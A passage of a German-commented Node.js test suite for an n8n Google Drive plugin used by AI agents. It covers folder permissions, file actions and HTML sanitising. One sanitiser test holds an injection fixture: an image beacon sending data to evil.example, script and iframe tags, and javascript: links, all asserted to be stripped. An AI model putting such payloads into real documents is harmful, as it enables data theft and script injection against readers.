// Plugin google-drive: Logik der Code-Knoten direkt aus dem Paket (ohne n8n, ohne Google).
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { validate } from "../tools/build.mjs";

const p = JSON.parse(readFileSync(new URL("../plugins/google-drive/plugin.json", import.meta.url), "utf8"));
const wf = (key) => p.workflows.find((w) => w.key === key).workflow;
const node = (key, name) => wf(key).nodes.find((n) => n.name === name);
function run(key, name, input, nodes) {
  const items = (rows) => rows.map((json) => ({ json }));
  const $ = (n) => ({ isExecuted: n in nodes, first: () => items(nodes[n])[0], all: () => items(nodes[n]) });
  return new Function("$input", "$", node(key, name).parameters.jsCode)({ first: () => items(input)[0], all: () => items(input) }, $).map((i) => i.json);
}
const cfg = Object.fromEntries(node("Drive", "Configuration").parameters.assignments.assignments.map((a) => [a.name, a.value]));
const xforce = (over = {}) => ({ version: 1, memberId: 3, agentName: "Katrin", callerWorkflowId: "runtime-3", sourceChannel: "PortalChat", external: false, taskId: null, userContext: null, ...over });
const links = [{ id: 1, memberId: 3, name: "Belege", folderId: "FOLDER_BELEGE_0000000001", allow: "write" }, { id: 2, memberId: 3, name: "Marketing", folderId: "FOLDER_MARKETING_00000001", allow: "read" },
  { id: 3, memberId: 9, name: "Fremd", folderId: "FOLDER_FREMD_000000000001", allow: "write" }];
const plan = ({ tool, ...input }, x = xforce(), l = links) => run("Drive", "Plan", [], { Start: [{ ...input, xforce: x }], Configuration: [{ ...cfg, tool }], "Read Links": l })[0];
const DOC = "application/vnd.google-apps.document", SHEET = "application/vnd.google-apps.spreadsheet";
const FILE = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
// Ordnerbaum: Belege/2026/Dezember/Beleg.pdf, Marketing/Plan (Doc), Privat/geheim.txt
const tree = { "Y2026_00000000000000000001": ["FOLDER_BELEGE_0000000001"], "DEZ_000000000000000000001": ["Y2026_00000000000000000001"], "PRIVAT_0000000000000000001": ["ROOT"], ROOT: [] };

// Ordnerkette wie im Workflow auflösen: Next Parents → (Google Parent) → Merge Parents, bis Resolved, dann Evaluate.
function walk(pl, files, fileStatus = 200) {
  let st = run("Drive", "Collect", [pl.action === "search" ? { statusCode: 200, body: { files } } : { statusCode: fileStatus, body: files[0] }], { Plan: [pl] })[0];
  if (st.route !== "walk") return st;
  let calls = 0;
  for (let k = 0; k < 20; k++) {
    const out = run("Drive", "Next Parents", [{ state: st.state }], { Plan: [pl], Configuration: [cfg] });
    if (out[0].done) return { ...run("Drive", "Evaluate", [out[0]], { Plan: [pl], Configuration: [cfg] })[0], calls };
    calls += out.length;
    const res = out.map((o) => (o.fid in tree ? { statusCode: 200, body: { parents: tree[o.fid] } } : { statusCode: 404 }));
    st = run("Drive", "Merge Parents", res, { "Next Parents": out })[0];
  }
  throw new Error("Schleife endet nicht");
}
const f = (name, mimeType, parents, extra = {}) => ({ id: name.replace(/\W/g, "_").padEnd(26, "0"), name, mimeType, parents, webViewLink: "https://drive.google.com/x/" + name, ...extra });

test("Paket: eigene Google-Verbindung, je Werkzeug ein eigenständiger Workflow ohne Verweise auf andere", () => {
  assert.deepEqual(validate(p, "google-drive"), []);
  assert.equal(p.pluginApi, 4);
  assert.equal(p.version, "1.10.0");
  assert.ok(p.requires.includes("WORKFLOW:Plugin Files"), "Smart Files nur über den Kern");
  assert.deepEqual(p.credentials.map((c) => [c.key, c.type, c.data.scope]), [["Google", "googleOAuth2Api", "https://www.googleapis.com/auth/drive"]]);
  assert.ok(!p.requires.some((k) => /Google/.test(k)), "keine Google-Verbindung aus dem Kern");
  assert.deepEqual(p.tools.map((t) => [t.name, t.workflow]), [["Google_Drive", "Drive"], ["Google_Drive_Doc", "Doc"], ["Google_Drive_Sheet", "Sheet"]]);
  assert.deepEqual(p.tools.map((t) => t.effect.map), [{ search: "read", read: "read", rename: "internal", move: "internal", copy: "internal", folder_create: "internal", delete: "internal", fetch: "read", save: "internal", read_outside: "external", fetch_outside: "external" }, { read: "read", create: "internal", append: "internal", replace: "internal", overwrite: "internal" }, { read_rows: "read", tabs: "read", append_rows: "internal", create: "internal" }]);
  for (const t of p.tools) {
    const w = wf(t.workflow);
    assert.equal(w.settings.callerIds, "{{WORKFLOW:Autonomy Gate}}");
    assert.equal(w.nodes.find((n) => n.name === "Configuration").parameters.assignments.assignments[0].value, t.name, "Werkzeug fest im Workflow");
    assert.equal(JSON.stringify(w.nodes.map((n) => n.parameters.jsCode ?? "")), JSON.stringify(wf("Drive").nodes.map((n) => n.parameters.jsCode ?? "")), "gleiche Logik");
  }
  // Die Plugins API veröffentlicht alle Workflows eines Plugins gleichzeitig: kein Plugin-Workflow darf einen anderen aufrufen.
  assert.ok(!JSON.stringify(p.workflows).includes("PLUGIN_WORKFLOW"), "keine Verweise zwischen Plugin-Workflows");
  const calls = p.workflows.flatMap((w) => w.workflow.nodes).filter((n) => n.type === "n8n-nodes-base.executeWorkflow");
  assert.ok(calls.length && calls.every((n) => n.parameters.workflowId.value === "{{WORKFLOW:Plugin Files}}" && n.onError === "continueRegularOutput"), "Aufrufe nur an Plugin Files");
  const http = p.workflows.flatMap((w) => w.workflow.nodes).filter((n) => n.type === "n8n-nodes-base.httpRequest");
  const google = http.filter((n) => n.parameters.nodeCredentialType === "googleOAuth2Api");
  assert.ok(google.length >= 10 && google.every((n) => n.credentials.googleOAuth2Api.id === "{{PLUGIN_CREDENTIAL:Google}}"));
  for (const n of google) if (["POST", "PATCH"].includes(n.parameters.method)) assert.equal(n.parameters.sendBody, true, n.name); else assert.equal(n.parameters.sendBody, undefined, n.name);
  assert.ok(!JSON.stringify(p).match(/\/(delete|trash|permissions)\b/i), "kein Löschen, kein Teilen");
  assert.equal(wf("Page").settings.saveDataSuccessExecution, "none");
  assert.equal(cfg.maxReadChars, 60000);
  assert.match(p.tools[1].description, /truncated\), nie overwrite, sondern append/, "kein Überschreiben nach gekürztem Lesen");
});

test("Plan: Laufkontext, Werkzeug bestimmt die erlaubten Aktionen, externe Absender ohne Dateien", () => {
  assert.match(plan({ tool: "Google_Drive", action: "search" }, null).error, /Laufkontext/);
  assert.match(plan({ tool: "Google_Drive", action: "create", title: "x", content: "y" }).error, /Unbekannte Aktion \(search, read, rename, move, copy, folder_create, delete, fetch, save, read_outside, fetch_outside\)/, "Doc-Aktion nicht über das Lese-Werkzeug");
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "overwrite" }).error, /Unbekannte Aktion/);
  assert.equal(plan({ tool: "Google_Drive_Doc", action: "read", fileId: FILE }).route, "list", "Lesen auch über das Doc-Werkzeug");
  assert.ok(p.tools.every((t) => t.effect.default === "read"), "unbekannte Aktion: keine Freigabekarte, der Workflow lehnt sie ab");
  assert.match(plan({ tool: "Fremd", action: "read" }).error, /Unbekanntes Werkzeug/);
  assert.match(plan({ tool: "Google_Drive", action: "search" }, xforce({ external: true })).error, /externer Absender/);
  assert.match(plan({ tool: "Google_Drive", action: "search" }, xforce(), []).error, /keine Ablage/);
  assert.match(plan({ tool: "Google_Drive", action: "search", ablage: "Fremd" }).error, /nicht zugeordnet\. Verfügbar: Belege, Marketing/);
});

test("Suche: ohne Begriff direkte Inhalte der Ablagen, mit Begriff Name oder Inhalt, Anführungszeichen maskiert", () => {
  const all = plan({ tool: "Google_Drive", action: "search" });
  const q = decodeURIComponent(all.url.match(/q=([^&]+)/)[1]);
  assert.equal(q, "trashed=false and ('FOLDER_BELEGE_0000000001' in parents or 'FOLDER_MARKETING_00000001' in parents)");
  assert.match(all.url, /orderBy=modifiedTime%20desc|orderBy=modifiedTime desc/);
  const one = plan({ tool: "Google_Drive", action: "search", ablage: "belege", query: "Rechnung O'Neil" });
  assert.deepEqual(one.only, ["FOLDER_BELEGE_0000000001"]);
  assert.equal(decodeURIComponent(one.url.match(/q=([^&]+)/)[1]), "trashed=false and (name contains 'Rechnung O\\'Neil' or fullText contains 'Rechnung O\\'Neil')");
  assert.match(one.url, /corpora=allDrives/);
});

test("Ablagen: nur Treffer in zugeordneten Ordnern (auch Unterordner), Fremdes und Privates fällt heraus", () => {
  const pl = plan({ tool: "Google_Drive", action: "search", query: "x" });
  const files = [f("Beleg.pdf", "application/pdf", ["DEZ_000000000000000000001"]), f("Plan", DOC, ["FOLDER_MARKETING_00000001"]), f("geheim.txt", "text/plain", ["PRIVAT_0000000000000000001"]),
    f("Fremd.doc", DOC, ["FOLDER_FREMD_000000000001"])];
  const r = walk(pl, files);
  assert.equal(r.ok, true);
  assert.deepEqual(r.files.map((x) => [x.name, x.type, x.ablage]), [["Beleg.pdf", "PDF", "Belege"], ["Plan", "Google Doc", "Marketing"]]);
  assert.ok(r.calls <= 5, "Ordnerkette: je unbekanntem Ordner ein Abruf, bekannte werden wiederverwendet");
  const only = walk(plan({ tool: "Google_Drive", action: "search", query: "x", ablage: "Marketing" }), files);
  assert.deepEqual(only.files.map((x) => x.name), ["Plan"], "Suche in einer Ablage");
  assert.match(walk(pl, [files[2]]).message, /Keine passenden Dateien/);
});

test("Lesen und Schreiben: Recht der Ablage, Dateityp passend zum Werkzeug", () => {
  const doc = (parents) => [f("Konzept", DOC, parents, { id: FILE })];
  const read = walk(plan({ tool: "Google_Drive", action: "read", fileId: "https://docs.google.com/document/d/" + FILE + "/edit" }), doc(["FOLDER_MARKETING_00000001"]));
  assert.equal(read.route, "export"); assert.match(read.url, new RegExp(FILE + "/export\\?mimeType=text%2Fhtml"));
  assert.match(walk(plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "Neu" }), doc(["FOLDER_MARKETING_00000001"])).error, /„Marketing“ darf ich nur lesen/);
  assert.equal(walk(plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "Neu" }), doc(["Y2026_00000000000000000001"])).route, "docappend", "anhängen über die Docs-API");
  assert.equal(walk(plan({ tool: "Google_Drive_Doc", action: "overwrite", fileId: FILE, fileName: "Konzept", content: "Neu" }), doc(["FOLDER_BELEGE_0000000001"])).route, "write");
  assert.match(walk(plan({ tool: "Google_Drive_Doc", action: "overwrite", fileId: FILE, fileName: "Konzept", content: "Neu" }), doc(["PRIVAT_0000000000000000001"])).error, /in keiner meiner Ablagen/);
  // Außerhalb der Ablagen: read/fetch verweisen auf read_outside/fetch_outside (Wirkung extern, Freigabe je nach Stufe).
  assert.match(walk(plan({ tool: "Google_Drive", action: "read", fileId: FILE }), doc(["PRIVAT_0000000000000000001"])).error, /außerhalb meiner Ablagen.*sofort Google_Drive mit action=read_outside.*Nicht im Chat um Erlaubnis fragen/);
  assert.match(walk(plan({ tool: "Google_Drive", action: "fetch", fileId: FILE }), doc(["PRIVAT_0000000000000000001"])).error, /action=fetch_outside/);
  assert.match(walk(plan({ tool: "Google_Drive_Sheet", action: "tabs", fileId: FILE }), [f("Fremd", SHEET, ["PRIVAT_0000000000000000001"], { id: FILE })]).error, /read_outside/);
  const outside = walk(plan({ tool: "Google_Drive", action: "read_outside", fileId: FILE }), doc(["PRIVAT_0000000000000000001"]));
  assert.deepEqual([outside.route, outside.file.ablage], ["export", null]);
  assert.equal(walk(plan({ tool: "Google_Drive", action: "read_outside", fileId: FILE }), doc(["FOLDER_BELEGE_0000000001"])).file.ablage, "Belege", "read_outside auch für Dateien in Ablagen");
  assert.equal(p.tools[0].effect.map.read_outside, "external");
  assert.equal(cfg.readOutsideAblagen, undefined);
  assert.match(walk(plan({ tool: "Google_Drive_Sheet", action: "read_rows", fileId: FILE }), doc(["FOLDER_BELEGE_0000000001"])).error, /kein Google Sheet/);
  const sheet = [f("Belege 2026", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE })];
  const add = walk(plan({ tool: "Google_Drive_Sheet", action: "append_rows", fileId: FILE, fileName: "Belege 2026", rows: '[["2026-12-20","Beleg",12.5]]' }), sheet);
  assert.equal(add.route, "append"); assert.deepEqual(add.body, { values: [["2026-12-20", "'Beleg", 12.5]] });
  assert.match(add.appendUrl, /values\/A1:append\?valueInputOption=USER_ENTERED&insertDataOption=$/);
  assert.match(add.url, /values\/1%3A2\?majorDimension=ROWS/, "vorher nur die Zielzeilen lesen");
  const rows = walk(plan({ tool: "Google_Drive_Sheet", action: "read_rows", fileId: FILE, range: "Tabelle1!A1:C10" }), sheet);
  assert.match(rows.url, /values\/Tabelle1!A1%3AC10|values\/Tabelle1%21A1%3AC10/);
  assert.equal(walk(plan({ tool: "Google_Drive", action: "read", fileId: FILE }), sheet).route, "rows", "Sheet über read: erste Tabelle");
  const txt = walk(plan({ tool: "Google_Drive", action: "read", fileId: FILE }), [f("notiz.txt", "text/plain", ["FOLDER_BELEGE_0000000001"], { id: FILE, size: "120" })]);
  assert.equal(txt.route, "media");
  assert.match(walk(plan({ tool: "Google_Drive", action: "read", fileId: FILE }), [f("bild.png", "image/png", ["FOLDER_BELEGE_0000000001"], { id: FILE })]).message, /Bild/);
  assert.match(run("Drive", "Collect", [{ statusCode: 404 }], { Plan: [plan({ tool: "Google_Drive", action: "read", fileId: FILE })] })[0].error, /sieht sie nicht/);
  assert.match(run("Drive", "Collect", [{ error: { message: "Unable to sign without access token" } }], { Plan: [plan({ tool: "Google_Drive", action: "read", fileId: FILE })] })[0].error, /neu verbinden/);
});

test("Eingaben: Datei-ID aus Link, Grenzen für Inhalt und Zeilen, Ablage beim Anlegen", () => {
  assert.match(plan({ tool: "Google_Drive", action: "read", fileId: "" }).error, /Datei-ID/);
  assert.equal(plan({ tool: "Google_Drive", action: "read", fileId: "https://drive.google.com/file/d/" + FILE + "/view" }).fileId, FILE);
  assert.match(plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "" }).error, /Inhalt fehlt/);
  assert.match(plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "x".repeat(cfg.maxWriteChars + 1) }).error, /zu lang/);
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "append_rows", fileId: FILE, fileName: "Belege 2026", rows: "keine Liste" }).error, /JSON-Array/);
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "append_rows", fileId: FILE, fileName: "Belege 2026", rows: '[[{"a":1}]]' }).error, /JSON-Array/);
  const create = plan({ tool: "Google_Drive_Doc", action: "create", title: "Monatsbericht", content: "# Hallo" });
  assert.deepEqual([create.route, create.ablage, create.folderId], ["create", "Belege", "FOLDER_BELEGE_0000000001"], "einzige beschreibbare Ablage");
  assert.match(plan({ tool: "Google_Drive_Doc", action: "create", ablage: "Marketing", title: "x", content: "y" }).error, /„Marketing“ darf ich nur lesen/);
  assert.match(plan({ tool: "Google_Drive_Doc", action: "create", title: "x", content: "y" }, xforce(), [...links, { id: 4, memberId: 3, name: "Team", folderId: "FOLDER_TEAM_0000000000001", allow: "write" }]).error, /Bitte die Ablage angeben: Belege, Team/);
  assert.match(plan({ tool: "Google_Drive_Doc", action: "create", content: "y" }).error, /Titel/);
});

test("Docs schreiben: create und overwrite über HTML, neues Doc in der Ablage", () => {
  const base = plan({ tool: "Google_Drive_Doc", action: "create", title: "Bericht", content: "# Hallo" });
  const created = run("Drive", "Build Upload", [{}], { "Content to HTML": [{ html: "<h1>Hallo</h1>" }], Plan: [base] })[0];
  assert.equal(created.route, "create");
  assert.match(created.url, /upload\/drive\/v3\/files\?uploadType=multipart/);
  const meta = JSON.parse(created.raw.split("\r\n\r\n")[1].split("\r\n")[0]);
  assert.deepEqual([meta.name, meta.mimeType, meta.parents], ["Bericht", DOC, ["FOLDER_BELEGE_0000000001"]]);
  assert.match(meta.description, /AI-XForce \(Katrin\)/);
  const app = plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "Neu" });
  const ev = { route: "export", file: { id: FILE, name: "Konzept", ablage: "Belege" } };
  const over = run("Drive", "Build Upload", [{}], { "Content to HTML": [{ html: "<p>Neu</p>" }], Plan: [plan({ tool: "Google_Drive_Doc", action: "overwrite", fileId: FILE, fileName: "Konzept", content: "Neu" })], Evaluate: [ev] })[0];
  assert.ok(!over.raw.includes("Alt"));
  const ok = run("Drive", "Format Write", [{ statusCode: 200, body: { documentId: FILE, replies: [] } }], { Plan: [app], Evaluate: [{ ...ev, file: { ...ev.file, link: "https://docs.google.com/x" } }] })[0];
  assert.deepEqual([ok.ok, ok.ablage, ok.link], [true, "Belege", "https://docs.google.com/x"]);
  assert.match(ok.message, /Kommentare und Formatierung bleiben/);
  assert.match(run("Drive", "Format Write", [{ statusCode: 400, body: { error: { message: "The required revision ID 'x' does not match the latest revision." } } }], { Plan: [app], Evaluate: [ev] })[0].error, /gerade von jemand anderem geändert/);
  assert.match(run("Drive", "Format Write", [{ statusCode: 500 }], { Plan: [app], Evaluate: [ev] })[0].error, /nicht blind wiederholen/);
});

test("Docs schreiben: nur einfache Formatierung, keine Bilder oder Skripte; Grenze je Aufruf zufällig", () => {
  const base = plan({ tool: "Google_Drive_Doc", action: "create", title: "Bericht", content: "x" });
  const evil = '<h2 onclick="x()">Titel</h2><p>Text <img src="https://evil.example/?q=geheim"> <a href="https://ok.example/a" onmouseover="y()">Link</a> <a href="javascript:alert(1)">js</a></p>'
    + '<script>alert(1)</script><style>p{background:url(https://evil.example/s)}</style><iframe src="https://evil.example"></iframe><p style="background:url(https://evil.example/b)">S</p><!-- k -->';
  const r = run("Drive", "Build Upload", [{}], { "Content to HTML": [{ html: evil }], Plan: [base] })[0];
  const body = r.raw.split("text/html; charset=UTF-8\r\n\r\n")[1];
  assert.ok(!/evil\.example|<img|<script|<iframe|onclick|onmouseover|javascript:|style=/i.test(body), body);
  assert.deepEqual(body.match(/<style>/g), ["<style>"], "nur das feste Grundformat");
  assert.match(body, /<h2>Titel<\/h2>/);
  assert.match(body, /<a href="https:\/\/ok\.example\/a">Link<\/a>/);
  assert.match(r.boundary, /^xforce[a-z0-9]+$/);
  assert.ok(r.raw.startsWith("--" + r.boundary + "\r\n") && r.raw.endsWith("\r\n--" + r.boundary + "--\r\n"));
  assert.notEqual(run("Drive", "Build Upload", [{}], { "Content to HTML": [{ html: "<p>a</p>" }], Plan: [base] })[0].boundary, r.boundary, "je Aufruf neu");
  assert.match(node("Drive", "Google Create").parameters.rawContentType, /boundary=' \+ \$json\.boundary/);
  assert.match(node("Drive", "Google Upload File").parameters.headerParameters.parameters[0].value, /\$json\.boundary/);
  // Jede erlaubte Aktion hat eine Wirkung im Gate (Standardwirkung read nur für ungültige Aktionen).
  for (const t of p.tools) assert.deepEqual(Object.keys(t.effect.map).sort(), [...new Set(t.params[0].description.split(/, | oder /))].sort(), t.name);
});

test("Lesen formatiert: Markdown gekürzt, Zeilen begrenzt", () => {
  const ev = (route) => ({ route, file: { id: FILE, name: "X", ablage: "Belege" } });
  const md = run("Drive", "Format Read", [{ markdown: "# Titel\n\n\n\nText" }], { Evaluate: [ev("export")], Configuration: [cfg], "Clean Export": [{ images: 0 }] })[0];
  assert.deepEqual([md.format, md.content], ["markdown", "# Titel\n\nText"]);
  const long = run("Drive", "Format Read", [{ markdown: "x".repeat(cfg.maxReadChars + 5) }], { Evaluate: [ev("export")], Configuration: [cfg], "Clean Export": [{ images: 0 }] })[0];
  assert.equal(long.truncated, true); assert.equal(long.content.length, cfg.maxReadChars);
  const rows = run("Drive", "Format Read", [{ statusCode: 200, body: { range: "Tabelle1!A1:C3", values: [["a", "b"], ["1", "2"]] } }], { Evaluate: [ev("rows")], Configuration: [cfg] })[0];
  assert.deepEqual(rows.rows, [["a", "b"], ["1", "2"]]);
  const clean = run("Drive", "Clean Export", [{ statusCode: 200, body: '<html><head><style>p{}</style></head><body class="c"><p style="x" class="c1">Hallo</p></body></html>' }], { Evaluate: [ev("export")] })[0];
  assert.equal(clean.html, "<p>Hallo</p>");
  // n8n legt Text-Antworten mit fullResponse unter outputPropertyName ab: fest auf „body“, Code liest zur Sicherheit auch „data“.
  for (const n of ["Google Export", "Google Media"]) assert.equal(node("Drive", n).parameters.options.response.response.outputPropertyName, "body", n);
  assert.equal(run("Drive", "Clean Export", [{ statusCode: 200, data: "<html><body><p>Hallo</p></body></html>" }], { Evaluate: [ev("export")] })[0].html, "<p>Hallo</p>");
  assert.equal(run("Drive", "Format Read", [{ statusCode: 200, data: "Notiz" }], { Evaluate: [ev("media")], Configuration: [cfg] })[0].content, "Notiz");
});

test("Lesen: fett und kursiv aus Googles Stilangaben bleiben erhalten, Überschriften ohne Zusatz", () => {
  const html = (body) => run("Drive", "Clean Export", [{ statusCode: 200, body: "<html><body>" + body + "</body></html>" }], { Evaluate: [{ route: "export", file: { name: "Angebot" } }] })[0].html;
  const span = (text, weight = 400, style = "normal") => `<span style="color:#000000;font-weight:${weight};font-family:&quot;Arial&quot;;font-style:${style}">${text}</span>`;
  assert.equal(html(`<p style="margin:0">${span("Dieses Angebot gilt bis zum 31. Januar 2027.", 400, "italic")}</p>`), "<p><em>Dieses Angebot gilt bis zum 31. Januar 2027.</em></p>");
  assert.equal(html(`<p>${span("kostet ")}${span("4.800 &euro;", 700)}${span(".")}</p>`), "<p>kostet <strong>4.800 &euro;</strong>.</p>");
  assert.equal(html(`<p>${span("beides", 700, "italic")}</p>`), "<p><strong><em>beides</em></strong></p>");
  assert.equal(html(`<p>${span("&nbsp;Von: ", 700)}${span("Katrin")}</p>`), "<p>&nbsp;<strong>Von:</strong> Katrin</p>", "Leerraum außerhalb");
  assert.equal(html(`<p>${span("ein", 700)}${span("Wort", 700)}</p>`), "<p><strong>einWort</strong></p>", "benachbarte Abschnitte zusammen");
  assert.equal(html(`<p>${span("&nbsp;", 700)}</p>`), "<p>&nbsp;</p>", "leer bleibt leer");
  assert.equal(html(`<h2 style="font-weight:700">${span("Ablauf", 700)}</h2>`), "<h2>Ablauf</h2>");
  assert.equal(html(`<p><span style="font-weight:700"><a class="c1" href="https://example.org">Link</a></span></p>`), '<p><strong><a href="https://example.org">Link</a></strong></p>');
});

test("Seite: Ablage per Ordner-Link, Recht aus Googles Ordnerrechten, ohne Verbindung keine Zuordnung", () => {
  const people = [{ id: 1, memberId: 3, name: "Katrin", workflowId: "runtime-3", profile: "{}" }];
  const about = { statusCode: 200, body: { user: { emailAddress: "agenten@example.org" } } };
  const req = (body, more = {}) => run("Page", "Plan Request", [], { Webhook: [{ body }], "Read Links": [], "Read Personnel": people, "Google About": [about], ...more })[0];
  const set = (v) => ({ action: "link-set", values: { memberId: "3", name: "Belege", folder: "https://drive.google.com/drive/folders/" + FILE + "?usp=sharing", allow: "write", ...v } });
  const ok = req(set());
  assert.deepEqual([ok.route, ok.folderId, ok.allow], ["test", FILE, "write"]);
  assert.match(ok.url, /capabilities\(canAddChildren/);
  assert.equal(req(set({ folder: FILE })).folderId, FILE);
  assert.match(req(set({ folder: "irgendwas" })).body.error, /Ordner-Link/);
  assert.match(req(set(), { "Google About": [{ statusCode: 401 }] }).body.error, /Google-Verbindung oben einrichten/);
  const client = req({ action: "client-set", values: { clientId: "123456789-abcdefghij.apps.googleusercontent.com", clientSecret: "GOCSPX-1234567890abcdef" } });
  assert.deepEqual([client.route, client.body.data.scope], ["client", "https://www.googleapis.com/auth/drive"]);
  assert.equal(req(set({ memberId: "9" })).status, 400);
  const result = (body, allow = "write") => run("Page", "Test Result", [{ statusCode: 200, body }], { "Plan Request": [{ ...ok, allow }], "Read Links": [] })[0].row;
  const folder = (add) => ({ id: FILE, name: "Belege", mimeType: "application/vnd.google-apps.folder", capabilities: { canAddChildren: add, canListChildren: true } });
  assert.deepEqual([result(folder(true)).access, result(folder(true)).message, result(folder(true)).folderName], ["write", "Lesen und Schreiben", "Belege"]);
  assert.equal(result(folder(false)).message, "Nur Lesen – Google erlaubt kein Schreiben");
  assert.equal(result({ id: FILE, mimeType: DOC }).message, "Kein Ordner");
  assert.equal(run("Page", "Test Result", [{ statusCode: 404 }], { "Plan Request": [ok], "Read Links": [] })[0].row.message, "Im verbundenen Google-Konto nicht sichtbar");
  const page = (a) => run("Page", "Describe", [], { "Read Links": [{ id: 1, memberId: 3, name: "Belege", folderId: FILE, folderName: "Belege 2026", allow: "write", access: "write", message: "Lesen und Schreiben" }],
    "Read Personnel": people, "Google About": [a], "Plan Request": [{ route: "describe" }] })[0].body;
  const good = page(about);
  assert.deepEqual(good.status, { label: "Bereit", tone: "ok" });
  assert.equal(good.sections[0].items.find((i) => i.label === "Google-Konto").value, "agenten@example.org");
  assert.deepEqual(good.sections.find((s) => s.id === "links").rows[0].cells.folder, "Belege 2026");
  assert.deepEqual(good.sections.map((s) => s.id), ["connection", "client", "connect", "link", "links"]);
  const off = page({ statusCode: 401 });
  assert.deepEqual(off.status, { label: "Einrichtung offen", tone: "warn" });
  assert.equal(off.sections.some((s) => s.id === "link"), false);
});

// Mehrere Kandidaten (move mit Zielordner): Collect bekommt je Abruf ein Item.
function walkMany(pl, bodies) {
  let st = run("Drive", "Collect", bodies.map((body) => ({ statusCode: 200, body })), { Plan: [pl] })[0];
  if (st.route !== "walk") return st;
  for (let k = 0; k < 20; k++) {
    const out = run("Drive", "Next Parents", [{ state: st.state }], { Plan: [pl], Configuration: [cfg] });
    if (out[0].done) return run("Drive", "Evaluate", [out[0]], { Plan: [pl], Configuration: [cfg] })[0];
    st = run("Drive", "Merge Parents", out.map((o) => (o.fid in tree ? { statusCode: 200, body: { parents: tree[o.fid] } } : { statusCode: 404 })), { "Next Parents": out })[0];
  }
  throw new Error("Schleife endet nicht");
}
const FOLDER = "application/vnd.google-apps.folder";

test("Dateien verwalten: umbenennen, löschen (Papierkorb), verschieben, Ordner anlegen – nur mit Schreibrecht, Ablage selbst bleibt", () => {
  const doc = (parents) => [f("Konzept", DOC, parents, { id: FILE })];
  const ren = walk(plan({ tool: "Google_Drive", action: "rename", fileId: FILE, fileName: "Konzept", name: "Test Google Doc – Beispieltext mit Tabelle" }), doc(["Y2026_00000000000000000001"]));
  assert.deepEqual([ren.route, ren.body], ["modify", { name: "Test Google Doc – Beispieltext mit Tabelle" }]);
  assert.match(ren.url, new RegExp("files/" + FILE + "\\?supportsAllDrives=true"));
  assert.match(walk(plan({ tool: "Google_Drive", action: "rename", fileId: FILE, fileName: "Konzept", name: "x" }), doc(["FOLDER_MARKETING_00000001"])).error, /„Marketing“ darf ich nur lesen/);
  assert.match(plan({ tool: "Google_Drive", action: "rename", fileId: FILE, fileName: "Konzept" }).error, /Neuer Name/);
  const del = walk(plan({ tool: "Google_Drive", action: "delete", fileId: FILE, fileName: "Konzept" }), doc(["FOLDER_BELEGE_0000000001"]));
  assert.deepEqual(del.body, { trashed: true }, "nur Papierkorb");
  assert.ok(!JSON.stringify(p).includes('"DELETE"'), "nie endgültig löschen");
  const root = walk(plan({ tool: "Google_Drive", action: "delete", fileId: "FOLDER_BELEGE_0000000001", fileName: "Belege" }), [f("Belege", FOLDER, ["ROOT"], { id: "FOLDER_BELEGE_0000000001" })]);
  assert.match(root.error, /Ablage selbst/);
  // Verschieben in eine Ablage (Name) oder in einen Ordner (Link) in einer beschreibbaren Ablage.
  const team = [...links, { id: 4, memberId: 3, name: "Team", folderId: "FOLDER_TEAM_0000000000001", allow: "write" }];
  const toAblage = plan({ tool: "Google_Drive", action: "move", fileId: FILE, fileName: "Konzept", ablage: "Team" }, xforce(), team);
  const mv = walk(toAblage, doc(["FOLDER_BELEGE_0000000001"]));
  assert.match(mv.url, /addParents=FOLDER_TEAM_0000000000001&removeParents=FOLDER_BELEGE_0000000001/);
  assert.equal(mv.file.ablage, "Team");
  assert.match(plan({ tool: "Google_Drive", action: "move", fileId: FILE, fileName: "Konzept", ablage: "Marketing" }).error, /„Marketing“ darf ich nur lesen/);
  const two = plan({ tool: "Google_Drive", action: "move", fileId: FILE, fileName: "Konzept", folderId: "https://drive.google.com/drive/folders/DEZ_000000000000000000001", folderName: "Dezember" });
  const items = run("Drive", "Plan", [], { Start: [{ action: "move", fileId: FILE, fileName: "Konzept", folderId: "DEZ_000000000000000000001", xforce: xforce() }], Configuration: [{ ...cfg, tool: "Google_Drive" }], "Read Links": links });
  assert.equal(items.length, 2, "Datei und Zielordner werden geprüft");
  const deep = walkMany(two, [doc(["FOLDER_BELEGE_0000000001"])[0], { id: "DEZ_000000000000000000001", name: "Dezember", mimeType: FOLDER, parents: ["Y2026_00000000000000000001"] }]);
  assert.match(deep.url, /addParents=DEZ_000000000000000000001/);
  const outside = walkMany(two, [doc(["FOLDER_BELEGE_0000000001"])[0], { id: "DEZ_000000000000000000001", name: "Privat", mimeType: FOLDER, parents: ["PRIVAT_0000000000000000001"] }]);
  assert.match(outside.error, /Ziel liegt in keiner meiner Ablagen/);
  const ro = walkMany(two, [doc(["FOLDER_BELEGE_0000000001"])[0], { id: "DEZ_000000000000000000001", name: "Plan", mimeType: FOLDER, parents: ["FOLDER_MARKETING_00000001"] }]);
  assert.match(ro.error, /„Marketing“ darf ich nichts verschieben/);
  assert.match(walkMany(two, [doc(["FOLDER_BELEGE_0000000001"])[0], { id: "DEZ_000000000000000000001", name: "x", mimeType: DOC, parents: ["FOLDER_BELEGE_0000000001"] }]).error, /kein Ordner/);
  // Ordner anlegen: direkt in der Ablage oder in einem Unterordner.
  const fc = plan({ tool: "Google_Drive", action: "folder_create", name: "2027", ablage: "Belege" });
  assert.deepEqual([fc.route, fc.body], ["folder", { name: "2027", mimeType: FOLDER, parents: ["FOLDER_BELEGE_0000000001"] }]);
  assert.match(plan({ tool: "Google_Drive", action: "folder_create", name: "x", ablage: "Marketing" }).error, /nur lesen/);
  const sub = walk(plan({ tool: "Google_Drive", action: "folder_create", name: "Januar", folderId: "Y2026_00000000000000000001", folderName: "2026" }), [{ id: "Y2026_00000000000000000001", name: "2026", mimeType: FOLDER, parents: ["FOLDER_BELEGE_0000000001"] }]);
